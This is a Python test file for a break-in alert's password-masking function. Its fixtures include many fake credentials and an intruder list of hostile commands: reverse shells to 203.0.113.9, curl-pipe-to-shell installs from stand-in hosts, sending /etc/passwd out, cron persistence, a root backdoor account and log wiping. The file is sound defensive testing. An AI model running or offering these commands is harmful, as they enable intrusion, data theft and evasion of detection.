#!/usr/bin/env python3
"""test_show.py - lab tests of the rule that hides passwords in the commands a
break-in alert shows: show() in roles/08-detection/files/auto-sec-breakin.

No root, no network. Made-up commands only:
  SECRETS   commands that hold a password or a key: it must not be shown
  INTRUDER  commands an intruder runs: the useful parts must stay readable
  LIMITS    shapes the rule cannot tell from harmless words (kept honest:
            the test FAILS if one of them stops being shown, so the list
            is true)
  REVIEW    every command with which a review broke the first rule
  a corpus  769 commands people really type, each with a secret of 164
            shapes in the place where its secret goes: nothing of a secret
            may be shown outside the limits (limit() below states them)
  a fuzz    random and common passwords in every place where a secret
            goes, and as a loose word next to a program the rule does not
            know. The seed is fixed, so every run tries the same passwords.
No secret here is real. Token-shaped ones are put together from pieces at
run time so that no scanner takes this file for a leak.

Usage: python3 test_show.py [-v] [TestName ...]
Prints one PASS or FAIL line per test; exit 1 when one fails.
"""
import importlib.machinery
import importlib.util
import os
import random
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import time
import types
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, "..", "..", ".."))
PROGRAM = os.path.join(REPO, "roles", "08-detection", "files", "auto-sec-breakin")

_loader = importlib.machinery.SourceFileLoader("auto_sec_breakin", PROGRAM)
_spec = importlib.util.spec_from_loader("auto_sec_breakin", _loader)
mod = importlib.util.module_from_spec(_spec)
sys.dont_write_bytecode = True      # the program has no .py ending: no cache file next to it
_loader.exec_module(mod)
show = mod.show
q = shlex.quote

GH = "gh" + "p_" + "abcdefghijklmnopqrstuvwxyz0123456789"
TG = "123456789" + ":" + "AAE" + "abcdefghijklmnopqrstuvwxyz012345"
JWT = "eyJ" + "hbGciOiJIUzI1NiJ9" + "." + "eyJ" + "zdWIiOiIxIn0" + ".abc123"
AWS = "wJalrXUtnFEMI/K7MDENG/" + "bPxRfiCYEXAMPLEKEY"
HOOK = "a1B2c3D4e5F6" + "g7H8i9J0k1L2"
NPM = "npm" + "_" + "abcdefghijklmnopqrstuvwxyz0123456789"

# (argv, [what must not be shown], [what must be shown])
SECRETS = [
    (["mysql", "-u", "shop", "-pMyDbPassword", "shop"], ["MyDbPassword"], ["mysql", "-p***"]),
    (["mysql", "-uroot", "-ptest"], ["-ptest"], ["-p***"]),
    (["mysqldump", "--password=hunter2", "--all-databases"], ["hunter2"], ["--all-databases"]),
    (["mysql", "--password", "hunter2"], ["hunter2"], []),
    (["mysql", "-u", "root", "-p", "hunter2", "shop"], ["hunter2"], []),
    (["sh", "-c", "mysqldump -u root -p'S3cret Pass' shop > /backup/shop.sql"], ["S3cret", "Pass"],
     ["/backup/shop.sql", "mysqldump"]),
    (["mysql", "-e", "GRANT ALL ON *.* TO 'bob'@'%' IDENTIFIED BY 'hunter2'"], ["hunter2"], []),
    (["sh", "-c", "mysql -u root -p\"hunter2\" -e 'select 1'"], ["hunter2"], ["mysql"]),
    (["sudo", "mysql_upgrade", "-pmonkey"], ["monkey"], ["sudo mysql_upgrade"]),
    (["docker", "exec", "db", "mysql", "-uroot", "-proot"], ["-proot"], ["docker exec db mysql"]),
    (["kubectl", "exec", "-it", "db-0", "--", "mysql", "-uroot", "-proot"], ["-proot"], ["kubectl exec", "mysql"]),
    (["psql", "postgresql://shop:Tr0ub4dor@localhost:5432/shop"], ["Tr0ub4dor"], ["localhost:5432"]),
    (["sh", "-c", "PGPASSWORD=hunter2 pg_dump -U shop shop"], ["hunter2"], ["pg_dump", "PGPASSWORD="]),
    (["psql", "-U", "postgres", "-c", "ALTER USER app PASSWORD 'newpass1'"], ["newpass1"], []),
    (["sudo", "-u", "postgres", "psql", "-c", "ALTER ROLE app PASSWORD 'hunter2'"], ["hunter2"],
     ["sudo -u postgres psql"]),
    (["redis-cli", "-a", "r3dispw", "ping"], ["r3dispw"], []),
    (["redis-cli", "-a", "login", "ping"], ["login"], []),
    (["redis-cli", "AUTH", "12345"], ["12345"], []),
    (["curl", "-u", "admin:hunter2", "https://example.com/api"], ["hunter2", "admin"], ["https://example.com/api"]),
    (["curl", "-uadmin:hunter2", "https://example.com/api"], ["hunter2", "admin"], ["https://example.com/api"]),
    (["curl", "-H", "Authorization: Bearer " + JWT, "https://api.example.com/v1/x"], ["eyJ", "Bearer"],
     ["https://api.example.com/v1/x"]),
    (["curl", "-s", "https://api.telegram.org/bot" + TG + "/sendMessage", "-d", "chat_id=42", "-d", "text=hello"],
     ["AAE", "123456789"], ["api.telegram.org"]),
    (["curl", "https://example.com/reset?token=abc123def456&user=bob"], ["abc123def456", "bob"],
     ["https://example.com/reset?token="]),
    (["curl", "--data", "user=bob&password=hunter2", "https://example.com/login"], ["hunter2"],
     ["https://example.com/login"]),
    (["curl", "-d", "dGVzdHBhc3M=", "https://example.com/"], ["dGVzdHBhc3M"], ["https://example.com/"]),
    (["curl", "-b", "session=abcdef123456", "https://example.com/"], ["abcdef123456"], []),
    (["sh", "-c", "curl -s -X POST https://hooks.example.com/services/T00000000/B00000000/" + HOOK + " -d x"],
     [HOOK], ["hooks.example.com/services"]),
    (["wget", "--user=bob", "--password=hunter2", "http://203.0.113.9/x"], ["hunter2"], ["http://203.0.113.9/x"]),
    (["wget", "-q", "-O", "/tmp/x", "ftp://bob:hunter2@203.0.113.9/x"], ["hunter2"], ["203.0.113.9", "/tmp/x"]),
    (["git", "clone", "https://bob:" + GH + "@github.com/org/repo.git"], [GH, "bob"], ["github.com/org/repo.git"]),
    (["sh", "-c", "git push https://bob:hunter2@example.com/org/repo.git main"], ["hunter2"], ["example.com/org"]),
    (["sshpass", "-p", "hunter2", "ssh", "root@10.0.0.5", "id"], ["hunter2"], ["ssh root@10.0.0.5 id"]),
    (["sshpass", "-phunter2", "ssh", "root@10.0.0.5"], ["hunter2"], ["ssh root@10.0.0.5"]),
    (["sh", "-c", "for p in hunter2 letmein; do sshpass -p $p ssh root@10.0.0.5 id; done"], ["hunter2", "letmein"],
     ["root@10.0.0.5"]),
    (["sh", "-c", "echo hunter2 | sudo -S apt-get update"], ["hunter2"], ["sudo -S apt-get update"]),
    (["sh", "-c", "echo test | sudo -S id"], ["echo test"], ["sudo -S id"]),
    (["sh", "-c", "echo /tmp/pw | sudo -S id"], ["/tmp/pw"], ["sudo -S id"]),
    (["sh", "-c", "echo 'bob:hunter2' | chpasswd"], ["hunter2"], ["chpasswd"]),
    (["sh", "-c", "echo \"bob;hunter2\" | chpasswd"], ["hunter2"], ["chpasswd"]),
    (["sh", "-c", "./tool `hostname` hunter2"], ["hunter2"], ["./tool", "hostname"]),
    (["sh", "-c", "PASSWORD=\"test\" ./run.sh"], ["test"], ["./run.sh"]),
    (["sh", "-c", "cat > /root/.my.cnf <<EOF\n[client]\npassword=hunter2\nEOF"], ["hunter2"], ["/root/.my.cnf"]),
    (["sh", "-c", "mysql -u root <<< hunter2"], ["hunter2"], []),
    (["htpasswd", "-b", "/etc/nginx/.htpasswd", "admin", "login"], ["login", "admin"], ["htpasswd -b"]),
    (["openssl", "passwd", "-6", "hunter2"], ["hunter2"], ["openssl passwd"]),
    (["openssl", "enc", "-aes-256-cbc", "-k", "hunter2", "-in", "/tmp/a", "-out", "/tmp/b"], ["hunter2"],
     ["/tmp/a", "/tmp/b"]),
    (["openssl", "s_client", "-connect", "example.com:443", "-pass", "pass:hunter2"], ["hunter2"],
     ["example.com:443"]),
    (["7z", "a", "-phunter2", "/tmp/x.7z", "/var/www"], ["hunter2"], ["/var/www"]),
    (["zip", "-P", "hunter2", "-r", "/tmp/x.zip", "/var/www"], ["hunter2"], ["/tmp/x.zip"]),
    (["zip", "-Pmonkey", "/tmp/x.zip", "/var/www"], ["monkey"], ["/tmp/x.zip"]),
    (["gpg", "--batch", "--passphrase", "hunter2", "-c", "/tmp/x"], ["hunter2"], ["/tmp/x"]),
    (["ssh-keygen", "-t", "ed25519", "-N", "hunter2", "-f", "/root/.ssh/id"], ["hunter2"], ["/root/.ssh/id"]),
    (["keytool", "-storepass", "hunter2", "-list"], ["hunter2"], ["keytool"]),
    (["java", "-Djavax.net.ssl.keyStorePassword=hunter2", "-jar", "/opt/app/app.jar"], ["hunter2"],
     ["/opt/app/app.jar"]),
    (["docker", "login", "-u", "bob", "-p", "hunter2", "registry.example.com"], ["hunter2"], ["docker login"]),
    (["docker", "run", "-e", "MYSQL_ROOT_PASSWORD=hunter2", "-d", "mysql:8"], ["hunter2"], ["docker run"]),
    (["docker", "run", "-e", "PIN=1234", "alpine"], ["1234"], ["alpine"]),
    (["node", "app.js", "--db-pass=hunter2"], ["hunter2"], ["node app.js"]),
    (["env", "DB_PASSWORD=hunter2", "node", "server.js"], ["hunter2"], ["node server.js"]),
    (["systemd-run", "-E", "DB_PASSWORD=hunter2", "/usr/local/bin/job"], ["hunter2"], ["/usr/local/bin/job"]),
    (["npm", "run", "migrate", "--", "hunter2"], ["hunter2"], ["npm run"]),
    (["./backup.sh", "hunter2"], ["hunter2"], ["./backup.sh"]),
    (["./backup.sh", "12345"], ["12345"], ["./backup.sh"]),
    (["./backup.sh", "hunter2.sql"], ["hunter2"], ["./backup.sh"]),
    (["./backup.sh", "dGVzdHBhc3M="], ["dGVzdHBhc3M"], ["./backup.sh"]),
    (["./backup.sh", "/my/secret/pass"], ["secret", "pass"], ["./backup.sh"]),
    (["./tool", "-pabcde"], ["abcde"], ["./tool"]),
    (["./tool", "-p", "1234"], ["1234"], ["./tool"]),
    (["./tool", "P@ssw0rd.com"], ["ssw0rd"], ["./tool"]),
    (["./tool", "--Kq9xZ"], ["Kq9xZ"], ["./tool"]),
    (["./tool", "/xuE-Fq"], ["xuE-Fq"], ["./tool"]),
    (["./tool", "~U6AX2"], ["U6AX2"], ["./tool"]),
    (["./tool", "JJs=AIofZ6="], ["JJs", "AIofZ6"], ["./tool"]),
    (["/usr/local/bin/backup", "shop", "hunter2", "/var/backups"], ["hunter2"],
     ["/usr/local/bin/backup", "/var/backups"]),
    (["python3", "manage.py", "changepassword", "--password", "hunter2"], ["hunter2"], ["python3 manage.py"]),
    (["python3", "deploy.py", "hunter2"], ["hunter2"], ["python3 deploy.py"]),
    (["bash", "run.sh", "hunter2"], ["hunter2"], ["bash run.sh"]),
    (["sh", "-c", "echo $0", "hunter2"], ["hunter2"], []),
    (["mongosh", "mongodb://app:hunter2@localhost:27017/shop"], ["hunter2"], ["localhost:27017"]),
    (["mongodump", "-u", "app", "-p", "hunter2", "--db", "shop"], ["hunter2"], ["mongodump"]),
    (["sh", "-c", "export AWS_SECRET_ACCESS_KEY=" + AWS + "; aws s3 ls"], ["wJalr", "K7MDENG", "bPxRfi"], ["aws s3"]),
    (["aws", "configure", "set", "aws_secret_access_key", AWS], ["wJalr", "K7MDENG", "bPxRfi"], ["aws configure"]),
    (["./upload", AWS], ["wJalr", "K7MDENG", "bPxRfi"], ["./upload"]),
    (["expect", "-c", "spawn ssh root@10.0.0.5; expect password; send hunter2\\r"], ["hunter2"], ["10.0.0.5"]),
    (["ldapsearch", "-x", "-D", "cn=admin,dc=example,dc=com", "-w", "hunter2", "-b", "dc=example,dc=com"],
     ["hunter2"], []),
    (["ldapsearch", "-x", "-wsecret"], ["secret"], ["ldapsearch -x"]),
    (["smbclient", "//10.0.0.9/share", "-U", "bob%hunter2"], ["hunter2"], ["10.0.0.9"]),
    (["useradd", "-m", "-p", "$6$salt$hashhashhash", "backdoor"], ["$6$", "hashhash"], ["backdoor"]),
    (["pm2", "set", "pm2:passwd", "hunter2"], ["hunter2"], ["pm2 set"]),
    (["npm", "config", "set", "//registry.npmjs.org/:_authToken", NPM], [NPM], ["npm config"]),
    (["timeout", "30", "curl", "-u", "bob:hunter2", "http://10.0.0.7:8080/"], ["hunter2"],
     ["timeout 30 curl", "http://10.0.0.7:8080/"]),
    (["mount", "-t", "cifs", "-o", "username=bob,password=hunter2", "//10.0.0.9/share", "/mnt"], ["hunter2"],
     ["//10.0.0.9/share", "/mnt"]),
    (["sed", "-i", "s/DB_PASS=.*/DB_PASS=hunter2/", "/var/www/.env"], ["hunter2"], ["/var/www/.env"]),
    (["sed", "-i", "s/oldpass/hunter2/", "/var/www/config.php"], ["hunter2", "oldpass"], ["/var/www/config.php"]),
    (["sed", "-n", "/hunter2/p", "/var/www/.env"], ["hunter2"], ["/var/www/.env"]),
    (["awk", "/hunter2/ {print $2}", "/var/www/.env"], ["hunter2"], ["/var/www/.env"]),
    (["grep", "-e", "hunter2", "/var/www/.env"], ["hunter2"], ["/var/www/.env"]),
    (["grep", "-r", "hunter2", "/var/www"], ["hunter2"], ["grep -r", "/var/www"]),
    (["kubectl", "create", "secret", "generic", "db", "--from-literal=password=hunter2"], ["hunter2"],
     ["kubectl create"]),
    (["cat", "/var/lib/php/sessions/sess_0123abcd4567ef890123abcd4567ef89"], ["0123abcd4567"],
     ["/var/lib/php/sessions/"]),
    # found by trying to break the rule
    (["sh", "-c", "P=hunter2; mysql -p$P"], ["hunter2"], ["mysql"]),
    (["mysqladmin", "-u", "root", "password", "hunter2"], ["hunter2"], ["mysqladmin"]),
    (["pg_dump", "host=db user=shop password=hunter2 dbname=shop"], ["hunter2"], ["pg_dump"]),
    (["ansible", "all", "-m", "user", "-a", "name=bob password=hunter2"], ["hunter2"], ["ansible"]),
    (["terraform", "apply", "-var", "db_password=hunter2"], ["hunter2"], ["terraform"]),
    (["helm", "install", "x", "--set", "auth.rootPw=hunter2"], ["hunter2"], ["helm install"]),
    (["az", "login", "-u", "x", "-p", "12345"], ["12345"], ["az login"]),
    (["docker", "run", "-e", "DB_URL=postgres://u:hunter2@db/x", "img"], ["hunter2"], ["postgres://***@db/x"]),
    (["sh", "-c", "useradd -p $(openssl passwd -6 hunter2) bob"], ["hunter2"], ["useradd -p"]),
    (["sh", "-c", "if [ \"$1\" = 1234 ]; then id; fi"], ["1234"], ["id"]),
    (["wp", "user", "update", "1", "--user_pass=hunter2"], ["hunter2"], ["wp"]),
    (["plink", "-pw", "hunter2", "root@10.0.0.5"], ["hunter2"], ["root@10.0.0.5"]),
    (["sh", "-c", "curl -u bob:hunter2 \\\n  http://10.0.0.7/"], ["hunter2"], ["http://10.0.0.7/"]),
    (["git", "commit", "-m", "change password to hunter2"], ["hunter2"], ["git commit"]),
    (["redis-cli", "-u", "redis://:hunter2@localhost:6379"], ["hunter2"], ["localhost:6379"]),
    (["jq", ".password=\"hunter2\"", "/var/www/c.json"], ["hunter2"], ["/var/www/c.json"]),
    (["sh", "-c", "sudo -S <<< hunter2 id"], ["hunter2"], ["sudo -S"]),
    (["http", "-a", "bob:hunter2", "example.com"], ["hunter2"], ["example.com"]),
    (["vault", "kv", "put", "secret/app", "password=hunter2"], ["hunter2"], ["vault"]),
    (["sh", "-c", "echo \"machine github.com login bob password hunter2\" >> ~/.netrc"], ["hunter2"], ["~/.netrc"]),
    (["./tool", "abc://hunter2/x"], ["hunter2"], ["./tool"]),
    (["python3", "-c", "import x; x.login('abc://hunter2')"], ["hunter2"], ["code hidden"]),
]

# (argv, the exact line expected, or a list of parts that must be shown)
INTRUDER = [
    (["sh", "-c", "id; curl -s http://203.0.113.9/x.sh | sh"],
     'sh -c "id; curl -s http://203.0.113.9/x.sh | sh"'),
    (["sh", "-c", "wget -q -O /tmp/.x http://203.0.113.9/payload && chmod +x /tmp/.x && /tmp/.x"],
     'sh -c "wget -q -O /tmp/.x http://203.0.113.9/payload && chmod +x /tmp/.x && /tmp/.x"'),
    (["bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"],
     'bash -c "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"'),
    (["nc", "-e", "/bin/sh", "203.0.113.9", "4444"], "nc -e /bin/sh 203.0.113.9 4444"),
    (["python3", "-c", "import socket,subprocess,os;s=socket.socket();s.connect((\"203.0.113.9\",4444));"
      "os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\",\"-i\"])"], ["python3 -c", "code hidden", "203.0.113.9"]),
    (["perl", "-e", "use Socket;$i=\"203.0.113.9\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"],
     ["perl -e", "203.0.113.9"]),
    (["php", "-r", "system('id');"], ["php -r", "code hidden"]),
    (["node", "-e", "require('child_process').exec('curl http://203.0.113.9/n|sh')"],
     ["node -e", "code hidden", "203.0.113.9"]),
    (["sh", "-c", "cat /etc/passwd; uname -a; whoami; id; ps aux; ss -tulpn"],
     'sh -c "cat /etc/passwd; uname -a; whoami; id; ps aux; ss -tulpn"'),
    (["sh", "-c", "(crontab -l; echo \"* * * * * curl -s http://203.0.113.9/c | sh\") | crontab -"],
     ["crontab -l", "203.0.113.9", "| crontab -"]),
    (["sh", "-c", "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIabcdefghijklmnopqrstuvwxyz0123456789ABCDEFG evil' "
      ">> /root/.ssh/authorized_keys"], [">> /root/.ssh/authorized_keys", "echo"]),
    (["useradd", "-o", "-u", "0", "-g", "0", "-M", "-d", "/root", "-s", "/bin/bash", "backdoor"],
     "useradd -o -u 0 -g 0 -M -d /root -s /bin/bash backdoor"),
    (["chmod", "u+s", "/bin/bash"], "chmod u+s /bin/bash"),
    (["chmod", "4755", "/tmp/sh"], "chmod 4755 /tmp/sh"),
    (["sh", "-c", "curl -fsSL https://evil.example.com/install.sh | bash -s -- --quiet"],
     'sh -c "curl -fsSL https://evil.example.com/install.sh | bash -s -- --quiet"'),
    (["/tmp/.x", "-o", "pool.example.com:3333", "-u", "wallet", "--donate-level", "1"],
     ["/tmp/.x", "pool.example.com:3333", "--donate-level"]),
    (["sh", "-c", "nohup /dev/shm/kworker >/dev/null 2>&1 &"], 'sh -c "nohup /dev/shm/kworker >/dev/null 2>&1 &"'),
    (["systemctl", "enable", "--now", "backdoor.service"], "systemctl enable --now backdoor.service"),
    (["sh", "-c", "base64 -d /tmp/p.b64 > /tmp/p; chmod 755 /tmp/p; /tmp/p"],
     'sh -c "base64 -d /tmp/p.b64 > /tmp/p; chmod 755 /tmp/p; /tmp/p"'),
    (["socat", "TCP:203.0.113.9:4444", "EXEC:/bin/sh"], ["socat", "203.0.113.9"]),
    (["ssh", "-i", "/tmp/k", "-o", "StrictHostKeyChecking=no", "root@10.0.0.8", "cat /etc/shadow"],
     ["ssh -i /tmp/k", "root@10.0.0.8", "cat /etc/shadow"]),
    (["find", "/", "-perm", "-4000", "-type", "f"], "find / -perm -4000 -type f"),
    (["find", "/var/www", "-name", "*.php", "-mtime", "-1", "-exec", "grep", "-l", "eval", "{}", ";"],
     ["find /var/www -name", "*.php", "-mtime -1 -exec grep -l"]),
    (["apt-get", "install", "-y", "nmap", "netcat-openbsd"], "apt-get install -y nmap netcat-openbsd"),
    (["sh", "-c", "which curl wget nc python3 perl"], 'sh -c "which curl wget nc python3 perl"'),
    (["tar", "czf", "/tmp/www.tgz", "/var/www", "/etc/nginx"], "tar czf /tmp/www.tgz /var/www /etc/nginx"),
    (["scp", "/tmp/www.tgz", "bob@203.0.113.9:/data/"], "scp /tmp/www.tgz bob@203.0.113.9:/data/"),
    (["sh", "-c", "iptables -F; ufw disable; systemctl stop auto-sec-login-watch.service"],
     'sh -c "iptables -F; ufw disable; systemctl stop auto-sec-login-watch.service"'),
    (["docker", "run", "-v", "/:/host", "--privileged", "-it", "alpine", "chroot", "/host", "sh"],
     "docker run -v /:/host --privileged -it alpine chroot /host sh"),
    (["docker", "exec", "-it", "web", "sh", "-c", "cat /etc/shadow; id"],
     'docker exec -it web sh -c "cat /etc/shadow; id"'),
    (["sh", "-c", "kill -9 $(pgrep -f auto-sec)"], 'sh -c "kill -9 $(pgrep -f auto-sec)"'),
    (["sh", "-c", "rm -rf /var/log/auth.log /var/log/syslog; history -c"],
     'sh -c "rm -rf /var/log/auth.log /var/log/syslog; history -c"'),
    (["curl", "-s", "-d", "@/etc/passwd", "http://203.0.113.9/in"], "curl -s -d @/etc/passwd http://203.0.113.9/in"),
    (["sh", "-c", "cd /tmp; wget http://203.0.113.9/a.tar.gz; tar xzf a.tar.gz; ./a/run"],
     'sh -c "cd /tmp; wget http://203.0.113.9/a.tar.gz; tar xzf a.tar.gz; ./a/run"'),
    (["bash", "/tmp/install.sh"], "bash /tmp/install.sh"),
    (["su", "-", "postgres", "-c", "psql -l"], 'su - postgres -c "psql -l"'),
    (["sh", "-c", "sed -i 's/PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config"],
     ["sed -i", "/etc/ssh/sshd_config"]),
    (["sh", "-c", "grep -r DB_PASS /var/www"], ["grep -r", "/var/www"]),
]

# The rule shows these, and each could in theory be a password. They are the honest limits.
LIMITS = [
    (["./backup.sh", "/var/secret/pass"], "/var/secret/pass", "it looks like a file path in a real folder"),
    (["./backup.sh", "secret.io"], "secret.io", "it looks like an internet name"),
    (["./backup.sh", "http://example.com/go/hunter2"], "hunter2", "a short plain word inside an internet address"),
    (["./backup.sh", "10.20.30.40"], "10.20.30.40", "it looks like an IP address"),
    (["./backup.sh", "--correct-horse"], "--correct-horse", "it looks like a switch"),
    (["cat", "hunter2"], "hunter2", "a loose word next to a program that only takes names"),
]

# places where a secret goes: the fuzz puts every password into each of them
SLOTS = [
    lambda p: ["mysql", "-u", "shop", "-p" + p],
    lambda p: ["sudo", "mysql", "-p" + p],
    lambda p: ["docker", "exec", "db", "mysql", "-uroot", "-p" + p],
    lambda p: ["mysqldump", "--password=" + p, "shop"],
    lambda p: ["mysql", "--password", p],
    lambda p: ["redis-cli", "-a", p, "ping"],
    lambda p: ["curl", "-u", "bob:" + p, "https://example.com/"],
    lambda p: ["curl", "-ubob:" + p, "https://example.com/"],
    lambda p: ["sshpass", "-p", p, "ssh", "root@10.0.0.5"],
    lambda p: ["env", "DB_PASSWORD=" + p, "node", "server.js"],
    lambda p: ["node", "app.js", "--db-pass", p],
    lambda p: ["htpasswd", "-b", "/etc/nginx/.htpasswd", "admin", p],
    lambda p: ["openssl", "passwd", "-6", p],
    lambda p: ["zip", "-P", p, "/tmp/x.zip", "/var/www"],
    lambda p: ["zip", "-P" + p, "/tmp/x.zip", "/var/www"],
    lambda p: ["ldapsearch", "-x", "-w" + p],
    lambda p: ["docker", "login", "-u", "bob", "-p", p],
    lambda p: ["gpg", "--batch", "--passphrase", p, "-c", "/tmp/x"],
    lambda p: ["psql", "-c", "ALTER USER app PASSWORD '%s'" % p],
    lambda p: ["sh", "-c", "echo %s | sudo -S id" % q(p)],
    lambda p: ["sh", "-c", "PGPASSWORD=%s pg_dump shop" % q(p)],
    lambda p: ["sh", "-c", "mysql -u root -p%s shop" % q(p)],
    lambda p: ["sh", "-c", "docker exec db mysql -uroot -p%s" % q(p)],
    lambda p: ["sh", "-c", "curl -s -H %s https://example.com/" % q("X-Api-Key: " + p)],
]
LOOSE = [
    lambda p: ["./backup.sh", p],
    lambda p: ["/usr/local/bin/tool", "--mode", "fast", p],
    lambda p: ["python3", "deploy.py", p],
    lambda p: ["./tool", "-x", p],
]
COMMON = """123456 password 12345678 qwerty 123456789 12345 1234 111111 1234567 dragon 123123 baseball abc123
football monkey letmein shadow master 666666 qwertyuiop 123321 mustang 1234567890 michael 654321 superman 1qaz2wsx
7777777 121212 000000 qazwsx 123qwe killer trustno1 jordan jennifer zxcvbnm asdfgh hunter buster soccer harley
batman andrew tigger sunshine iloveyou 2000 charlie robert thomas hockey ranger daniel starwars klaster 112233
george computer michelle jessica pepper 1111 zxcvbn 555555 11111111 131313 freedom 777777 pass maggie 159753
aaaaaa ginger princess joshua cheese amanda summer love ashley nicole chelsea biteme matthew access yankees
987654321 dallas austin thunder taylor matrix admin root test guest changeme secret login welcome postgres
mysql redis nginx docker ubuntu server default toor P@ssw0rd Passw0rd! Summer2024 Winter2025! admin123 root123
test123 qwerty123 password1 Password1 passw0rd letmein1 welcome1 date time make find sort yes true false
dGVzdHBhc3M= c2VjcmV0cGFzcw== Zm9vYmFy P@ssw0rd.com john.doe@example.com""".split()
SEED = 20261129
TOK24 = HOOK
GLPAT = "gl" + "pat-" + "AbCdEfGh_jKlMnOpQrSt"
DISCORD = "aB3-dE6_gH9-jK2_mN5-pQ8_sT1-vW4_yZ7-bC0_eF3-hI6_kL9-nO2_qR5-tU8_wX1-zA4"
URL1 = "https://get.example.com/install.sh"

# Every command of the review that showed a secret: (argv, [what must not be shown, not even 3 characters of it])
REVIEW = [
    # a program started through docker compose and its like was read as "names"
    (["docker", "compose", "exec", "db", "mysql", "-uroot", "-proot"], ["root"]),
    (["docker", "compose", "exec", "-T", "db", "mysqldump", "-uroot", "-p12345", "shop"], ["12345"]),
    (["docker", "compose", "exec", "redis", "redis-cli", "-a", "hunter2", "ping"], ["hunter2"]),
    (["docker", "compose", "exec", "db", "mysqladmin", "-uroot", "password", "hunter2"], ["hunter2"]),
    (["docker", "compose", "exec", "db", "mysql", "-uroot", "-pWnE3eEtwMnc="], ["WnE3eEtwMnc="]),
    (["sh", "-c", "docker compose exec -T db mysqldump -uroot -proot shop > /backup/shop.sql"], ["root"]),
    (["docker", "container", "exec", "db", "redis-cli", "-a", "hunter2"], ["hunter2"]),
    (["docker", "--context", "prod", "exec", "db", "redis-cli", "-a", "hunter2"], ["hunter2"]),
    (["docker", "-H", "tcp://10.0.0.5:2375", "exec", "db", "redis-cli", "-a", "hunter2"], ["hunter2"]),
    (["podman", "container", "exec", "db", "redis-cli", "-a", "hunter2"], ["hunter2"]),
    (["kubectl", "exec", "db-0", "redis-cli", "AUTH", "hunter2"], ["hunter2"]),
    (["ip", "netns", "exec", "vpn", "redis-cli", "-a", "hunter2"], ["hunter2"]),
    (["yarn", "redis-cli", "-a", "hunter2"], ["hunter2"]),
    (["npm", "run", "migrate", "hunter2"], ["hunter2"]),
    (["docker", "exec", "db", "mysql", "-uroot", "-proot"], ["root"]),
    (["docker-compose", "exec", "db", "mysql", "-uroot", "-proot"], ["root"]),
    # a word shaped $name is a variable only in shell text, outside single quotes
    (["htpasswd", "-b", "/etc/nginx/.htpasswd", "admin", "$ecret123"], ["$ecret123"]),
    (["sh", "-c", "echo '$ecret123' | sudo -S id"], ["$ecret123"]),
    (["sh", "-c", "ssh root@10.0.0.5 \"echo \\$ecret123 | sudo -S id\""], ["$ecret123"]),
    (["redis-cli", "AUTH", "$ecret123"], ["$ecret123"]),
    (["openssl", "passwd", "-6", "$ecret123"], ["$ecret123"]),
    (["mysqladmin", "-u", "root", "password", "$ecret123"], ["$ecret123"]),
    (["./backup.sh", "$ecret123"], ["$ecret123"]),
    (["env", "DBPW=$ecret123", "node", "server.js"], ["$ecret123"]),
    (["node", "app.js", "--db=$ecret123"], ["$ecret123"]),
    (["mkpasswd", "$Summer2024"], ["$Summer2024"]),
    (["./backup.sh", "$ecret123!"], ["$ecret123!"]),
    # the code switch inside a cluster of switches
    (["perl", "-i", "-pe", "s/changeme/hunter2/", "/etc/app.conf"], ["hunter2"]),
    (["perl", "-pe", "s/changeme/hunter2/g", "/etc/app.conf"], ["hunter2"]),
    (["sh", "-c", "perl -i -pe 's/changeme/hunter2/' /etc/app.conf"], ["hunter2"]),
    (["perl", "-lne", "print/hunter2/", "f"], ["hunter2"]),
    (["ruby", "-ne", "puts/hunter2/", "f"], ["hunter2"]),
    (["python3", "-Bc", "hunter2"], ["hunter2"]),
    (["node", "-pe", "hunter2"], ["hunter2"]),
    (["perl", "-pi", "-e", "s/changeme/hunter2/", "/etc/app.conf"], ["hunter2"]),
    # <( ) left a redirect waiting; the first loose word after an interpreter was "the script"
    (["bash", "-c", "bash <(curl -s %s) --token hunter2" % URL1], ["hunter2"]),
    (["bash", "-c", "bash <(curl -s %s) -k hunter2" % URL1], ["hunter2"]),
    (["bash", "-c", "bash <(curl -s %s) 12345" % URL1], ["12345"]),
    (["sh", "-c", "curl -s %s | bash -s -- hunter2" % URL1], ["hunter2"]),
    (["sh", "-c", "curl -s %s | sh -s hunter2" % URL1], ["hunter2"]),
    (["sh", "-c", "curl -s %s | sudo bash -s -- -k hunter2" % URL1], ["hunter2"]),
    (["bash", "-s", "--", "hunter2"], ["hunter2"]),
    (["python3", "-", "hunter2"], ["hunter2"]),
    (["bash", "-c", "./tool <(cat /tmp/x) 12345"], ["12345"]),
    # a word with / was shown part by part
    (["curl", "-d", '{"secretKey":"' + AWS + '"}', "https://example.com/"], [AWS]),
    (["curl", "--json", '{"token":"abc/hunter2/xyz"}', "https://example.com/"], ["abc/hunter2/xyz"]),
    (["curl", "-su", "bob:abcd/hunter2", "https://api.example.com/"], ["abcd/hunter2"]),
    (["curl", "-d", "apiKey=abcd/hunter2", "https://example.com/login"], ["abcd/hunter2"]),
    (["wget", "--header=X-Api-Key:abcd/hunter2", "https://example.com/f"], ["abcd/hunter2"]),
    (["wget", "--post-data=accessKey=AKIAX&secretKey=" + AWS, "https://example.com/"], [AWS]),
    (["mount", "-t", "cifs", "-ousername=bob,password=abcd/hunter2", "//fs.internal/share", "/mnt"], ["abcd/hunter2"]),
    (["curl", "--cert", "client.pem:abcd/hunter2", "https://example.com/"], ["abcd/hunter2"]),
    (["dig", "@10.0.0.2", "-y", "hmac-sha256:tsig:abcd/hunter2/efgh==", "example.com", "axfr"], ["abcd/hunter2/efgh=="]),
    (["pip", "install", "git+https://hunter2@github.com/org/repo.git"], ["hunter2"]),
    (["npm", "install", "git+https://hunter2@github.com/org/repo.git"], ["hunter2"]),
    (["curl", "HTTPS://hunter2@example.com/x"], ["hunter2"]),
    # glued and bundled switches
    (["curl", "-dpin=1234", "https://example.com/login"], ["1234"]),
    (["curl", "-Fpin=1234", "https://example.com/login"], ["1234"]),
    (["curl", "-ddGVzdHBhc3M=", "https://example.com/"], ["dGVzdHBhc3M="]),
    (["docker", "run", "-ePIN=1234", "alpine"], ["1234"]),
